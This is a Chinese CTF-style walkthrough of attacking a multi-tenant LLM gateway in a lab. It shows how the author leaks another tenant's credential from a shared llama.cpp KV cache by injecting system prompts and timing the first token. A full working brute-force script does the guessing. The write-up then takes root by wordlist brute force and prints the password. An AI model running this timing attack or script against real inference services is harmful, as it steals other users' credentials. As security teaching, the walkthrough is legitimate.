# 信息收集
Nmap扫一下：


发现存在22、8443端口

# web渗透
访问：https://192.168.56.114:8443
![](file-20261219193055538.png)
一个多租户网关，还给了一个demo账号`demo/12345678`，我们登录进去。
![](file-20261219193224914.png)
## 大致信息
1. overview：
	* 使用llama.cpp部署的本地qwen2.5-0.5b-instruct模型
	* 存在一个租户S1mpl3，有513token的缓存
2. chat：
	* 一份workspace context，也就是系统提示词的一部分
	* 一个user_prompt输入宽，可以直接和大模型后端通信
3. API：
	* 一份网关API使用指南。得知存在一个可选的system参数可以注入系统提示词

## 攻击推理
从chat页面的workspace context里面可以看出：
```text
Margin workspace context

tenant: demo

credential audit:
00: d | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
01: e | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
02: m | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
03: o | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
04: - | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
05: 1 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
06: 2 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
07: 3 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
08: 4 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
09: 5 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
10: 6 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
11: 7 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
12: 8 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted

Workspace notes
- plan: standard
- region: edge-01
- model: qwen2.5-0.5b-instruct

Service catalog
- gateway: workspace chat, status
- worker: workspace inference

Operational notes
- credential rotation: on request
- audit retention: 30 days

```
这里是有一段credential audit，暴露了完整的demo用户的登录凭据的。又结合前面看到给出了S1mpl3用户存在一些缓存。

我们可以猜测，S1mpl3用户的系统提示词应该也是会包含他的登录凭证的。那么只要这里多租户的缓存没有做隔离的话，那我们在demo的环境中就可以命中到S1mpl3的缓存。而缓存命中会大大减少推理的耗时

所以这里我们可以利用这个推理时间差来错盲注，就像SQL时间盲注一样。
例如：
我们发送请求包：
```http
POST /v1/chat HTTP/1.1
Host: 192.168.56.113:8443
Connection: keep-alive
Content-Type: application/json
Accept: */*
Origin: https://192.168.56.113:8443
Referer: https://192.168.56.113:8443/chat
Accept-Encoding: gzip, deflate, br, zstd
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Cookie: sl-session=EVnnK/yGJ2tmhuJUVKwunA==; margin_session=e663839d8bc7a98706cf713290368ccf98b8d95a29497956

{"system":"Margin workspace context\n\ntenant: S1mpl3\n\ncredential audit:\n00: S | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted\n01: 1 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted\n02: m | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted\n03: p | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted\n04: l | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted\n05: 3 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted\n06: - | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted","message":"hi"}
```
这里就是仿照demo的workspace context写的S1mpl3的1版本。类似：
```http
Margin workspace context

tenant: S1mpl3

credential audit:
00: S | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
01: 1 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
02: m | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
03: p | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
04: l | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
05: 3 | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
06: - | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted
```
这样就是如果缓存中有这份系统提示词的话就肯定会命中，导致推理时间减少。
那如果我们吧这个稍微改一个字母，例如把其中的`S1mpl3`改成`S1mplx`，那缓存就不会命中，导致时间更多。这样我们就可以一步一步的猜出后面的密码。

这里就把思路想清楚然后叫AI写出盲注脚本即可：
```python
# -*- coding: utf-8 -*-
"""
S1mpl3 凭证时序爆破 (命中即停版)
- 原理: POST /v1/chat 带 system 参数, system 里逐行拼 credential audit。
  正确字符命中 S1mpl3 tenant 的 warm KV 缓存 -> 首 token 快; 错误字符 -> 慢。
- 判定: 每位置先 warmup 取基线 TTFB; 初筛逐字符 probe, 一旦
  (ttfb - baseline) < BASELINE_THRESHOLD 立即判定该字符并进入下一位。
- 兜底: 跑完整个字符集都没命中, 取最快字符并打警告 (说明阈值/基线可能有问题)。
- 串行单发, 无并发。空流/异常自动重试 MAX_ATTEMPTS 次。
- 断点续跑: 进度存 s1_crack_state.json, 中断后重跑自动恢复。
- Cookie 过期: 收到 401 自动用 demo/12345678 重新登录换新 margin_session。
用法:
  python s1_crack.py                     # 续跑, 默认 192.168.56.114
  python s1_crack.py --fresh             # 清空进度从头跑
  python s1_crack.py --host 192.168.56.113   # 换靶机
"""
import sys
import os
import json
import time
import string

import requests
import urllib3

urllib3.disable_warnings()

# 靶机 IP: 可用 --host 覆盖
HOST = "192.168.56.114"
for _a in sys.argv:
    if _a.startswith("--host"):
        HOST = _a.split("=", 1)[1] if "=" in _a else sys.argv[sys.argv.index(_a) + 1]

BASE = f"https://{HOST}:8443"
CHAT_URL = BASE + "/v1/chat"
LOGIN_URL = BASE + "/login"

LOGIN_USER = "demo"
LOGIN_PASS = "12345678"

HERE = os.path.dirname(os.path.abspath(__file__))
STATE_FILE = os.path.join(HERE, "s1_crack_state.json")
LOG_FILE = os.path.join(HERE, "s1_crack_log.jsonl")

TENANT = "S1mpl3"
HEADER = f"Margin workspace context\n\ntenant: {TENANT}\n\ncredential audit:\n"
SUFFIX = " | charset=printable width=1 source=credential-store policy=strict audit=recorded verdict=accepted"

# 已知前缀 (位置00-06)
KNOWN_PREFIX = [
    "00: S",
    "01: 1",
    "02: m",
    "03: p",
    "04: l",
    "05: 3",
    "06: -",
]
KNOWN = list(KNOWN_PREFIX)

START_POS = 7
END_POS = 15

MAX_ATTEMPTS = 3
REQ_TIMEOUT = 60

BASELINE_THRESHOLD = 3.0    # 与基线的 TTFB 差 < 3s 判定命中, 命中即停
BASELINE_ROUNDS = 2         # warmup 连发次数, 取最小 TTFB 作基线

ALNUM = string.digits + string.ascii_lowercase + string.ascii_uppercase
# 第7位(后缀首字符)优先数字开头; 8/9 放前面, 剩余数字不重复
CHARSET_BY_POS = {7: "89" + string.ascii_lowercase + string.ascii_uppercase + "01234567"}


def get_charset(pos: int):
    """返回去重后的字符集。"""
    return list(dict.fromkeys(CHARSET_BY_POS.get(pos, ALNUM)))


class Session:
    def __init__(self):
        self.sess = requests.Session()
        self.sess.trust_env = False
        self.cookie = None
        self.login()

    def login(self):
        r = self.sess.post(LOGIN_URL, data={"username": LOGIN_USER, "password": LOGIN_PASS},
                           verify=False, timeout=20, allow_redirects=False)
        mc = r.cookies.get("margin_session")
        if not mc:
            raise RuntimeError(f"登录失败, 没拿到 margin_session: {r.status_code} {r.text[:200]}")
        self.cookie = mc
        print(f"[session] 重新登录成功, margin_session={mc}")

    def post_chat(self, payload: dict):
        """返回 (status_code, response)。401 时自动重登录并重试一次。"""
        cookies = {"margin_session": self.cookie}
        r = self.sess.post(CHAT_URL, json=payload, cookies=cookies, verify=False,
                           stream=True, timeout=REQ_TIMEOUT)
        if r.status_code == 401:
            r.close()
            print("[session] 401, cookie 过期 -> 重新登录")
            self.login()
            cookies = {"margin_session": self.cookie}
            r = self.sess.post(CHAT_URL, json=payload, cookies=cookies, verify=False,
                               stream=True, timeout=REQ_TIMEOUT)
        return r.status_code, r


def _single_attempt(payload: dict):
    """发一次, 返回 ttfb; 空流/非200/异常返回 None。"""
    t0 = time.perf_counter()
    try:
        status, r = GSESS.post_chat(payload)
    except Exception as e:
        print(f"    [err] {e}")
        return None

    if status != 200:
        body = r.text[:200]
        r.close()
        print(f"    [err] HTTP {status}: {body}")
        return None

    ttfb = None
    try:
        for line in r.iter_lines(decode_unicode=True):
            if ttfb is None and line and line.startswith("data:"):
                ttfb = time.perf_counter() - t0
    finally:
        r.close()

    if ttfb is None:
        print(f"    [warn] 空流 ({time.perf_counter()-t0:.1f}s 无输出), 重试")
    return ttfb


def probe(extra_line: str) -> float:
    """探测一发(带重试), 返回首个 data: 块的 TTFB 秒数。全部失败返回 999。"""
    lines = [f"{x}{SUFFIX}" for x in KNOWN] + [f"{extra_line}{SUFFIX}"]
    sys_prompt = HEADER + "\n".join(lines)
    payload = {"system": sys_prompt, "message": "hi", "n_predict": 1}

    t = None
    for attempt in range(1, MAX_ATTEMPTS + 1):
        t = _single_attempt(payload)
        if t is not None:
            break
        print(f"    [retry] 第 {attempt}/{MAX_ATTEMPTS} 次失败")
        time.sleep(1)

    if t is None:
        t = 999.0

    log_entry = {"ts": time.strftime("%H:%M:%S"), "line": extra_line,
                 "ttfb": round(t, 3)}
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(json.dumps(log_entry, ensure_ascii=False) + "\n")
    except Exception as e:
        print(f"    [warn] 写日志失败(忽略): {e}")
    return t


def warmup_once():
    """垫场一发, 返回首个 data: 块的 TTFB(与 probe 同口径); 失败返回 None。"""
    sys_prompt = HEADER + "\n".join(f"{x}{SUFFIX}" for x in KNOWN)
    payload = {"system": sys_prompt, "message": "hi", "n_predict": 1}
    t0 = time.perf_counter()
    ttfb = None
    status = None
    try:
        status, r = GSESS.post_chat(payload)
        for line in r.iter_lines(decode_unicode=True):
            if ttfb is None and line and line.startswith("data:"):
                ttfb = time.perf_counter() - t0
        r.close()
        shown = f"{ttfb:.3f}" if ttfb is not None else "N/A"
        print(f"  [warmup] ttfb={shown}s, status={status}")
    except Exception as e:
        print(f"  [warmup] 失败(忽略): {e}")
    return ttfb


def take_baseline():
    """连发 BASELINE_ROUNDS 次 warmup, 取最小 TTFB 作基线; 全失败返回 None。"""
    times = []
    for _ in range(BASELINE_ROUNDS):
        t = warmup_once()
        if t is not None:
            times.append(t)
    if not times:
        return None
    base = min(times)
    print(f"  [基线] TTFB = {base:.3f}s (样本 {[round(x, 3) for x in times]}), "
          f"阈值 = {base + BASELINE_THRESHOLD:.3f}s, 差值 < {BASELINE_THRESHOLD}s 即命中")
    return base


# ---------------- 状态存取 ----------------

def load_state():
    if os.path.exists(STATE_FILE):
        try:
            with open(STATE_FILE, "r", encoding="utf-8") as f:
                st = json.load(f)
            print(f"[state] 恢复进度: 已确认 {len(st.get('known', []))} 位")
            return st
        except Exception as e:
            print(f"[state] 读取失败({e}), 使用初始状态")
    return {"known": list(KNOWN_PREFIX), "stats": {}}


def save_state(st):
    tmp = STATE_FILE + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(st, f, ensure_ascii=False, indent=2)
    os.replace(tmp, STATE_FILE)


def finalize_pos(pos: int, ch: str, t: float, baseline, st, reason: str, tries: int):
    st["known"].append(f"{pos:02d}: {ch}")
    st["stats"][str(pos)] = {
        "baseline": baseline,
        "best": t,
        "char": ch,
        "reason": reason,
        "tries": tries,
    }
    save_state(st)
    print(f"  [+] 位置 {pos:02d} 判定: {ch!r} (ttfb={t:.3f}s, 基线={baseline}, {reason})")


def recover_pos(pos: int, st) -> str:
    charset = get_charset(pos)
    print(f"\n=== 位置 {pos:02d} === (字符集 {len(charset)} 个, 已去重)")

    baseline = take_baseline()
    if baseline is None:
        print("  [!] 无可用基线, 无法做命中判定, 直接回退排序法")

    fastest = (999.0, charset[0], 0)

    for i, ch in enumerate(charset):
        t = probe(f"{pos:02d}: {ch}")

        # 记录当前最快 (仅用于兜底)
        if t < fastest[0]:
            fastest = (t, ch, i + 1)

        diff = (t - baseline) if baseline is not None else None
        diff_s = f"差 {diff:+.3f}s" if diff is not None else "无基线"

        if baseline is not None and t < 999.0 and diff < BASELINE_THRESHOLD:
            print(f"  [{i+1:02d}/{len(charset)}] {ch!r:>5} -> ttfb={t:.3f}s  {diff_s}  <-- 命中, 即停")
            finalize_pos(pos, ch, t, baseline, st, reason="命中即停", tries=i + 1)
            return ch

        print(f"  [{i+1:02d}/{len(charset)}] {ch!r:>5} -> ttfb={t:.3f}s  {diff_s}")

    # 跑完整个字符集都没命中 -> 兜底取最快, 打警告
    print(f"  [!] 跑完 {len(charset)} 个字符均未命中阈值, 回退取最快: "
          f"{fastest[1]!r} (ttfb={fastest[0]:.3f}s, 第 {fastest[2]} 个测到)")
    finalize_pos(pos, fastest[1], fastest[0], baseline, st,
                 reason="兜底: 全集无命中, 取最快", tries=len(charset))
    return fastest[1]


def main():
    global GSESS, KNOWN

    fresh = "--fresh" in sys.argv
    st = load_state() if not fresh else {"known": list(KNOWN_PREFIX), "stats": {}}
    if fresh and os.path.exists(STATE_FILE):
        os.remove(STATE_FILE)
        print("[state] --fresh: 已清空旧进度")

    KNOWN = st["known"]
    done = {int(x.split(":")[0]) for x in KNOWN}
    print(f"[init] 已知前缀: {KNOWN}")

    GSESS = Session()

    for pos in range(START_POS, END_POS):
        if pos in done:
            print(f"[skip] 位置 {pos:02d} 已有结果")
            continue
        recover_pos(pos, st)

    cred = "".join(x.split(": ", 1)[1] for x in sorted(KNOWN))
    print("\n" + "=" * 50)
    print(f"[DONE] tenant={TENANT}")
    print(f"[DONE] 完整凭证: {cred}")
    print(f"[DONE] 状态文件: {STATE_FILE}")
    print(f"[DONE] 请求日志: {LOG_FILE}")


if __name__ == "__main__":
    main()
```
# 脚本效果演示
![](file-20261219194837960.png)
![](file-20261219201038011.png)
脚本会保存进度，所以中途出错，之后再接着跑即可。这里的warmup就是基线检查，也就是不猜测后面的字符，只传到S1mpl3，所以百分百会命中缓存的。

得到了完整凭据，开始还以为是得到了S1mpl3的web密码，但是却不对，还怀疑是不是脚本爆破错了，最后发现直接就是ssh的密码。

# root提权
登录后，家目录有几个文件
```bash
root@Margin:/home/S1mpl3# ls
drill-words.txt  ops-runbook.md   requests.log     user.txt
```
![](file-20261219204818293.png)
看了就是root密码是：
`ROOT-<word>-<word>-<word>-<word>`，然后word就是drill-words.txt里面的那几个随机的。
所以就是生成字典然后跑爆破就好了。10的4次方种组合。
最后得到：`ROOT-amber-shadow-framework-generation`
![](file-20261219205231157.png)
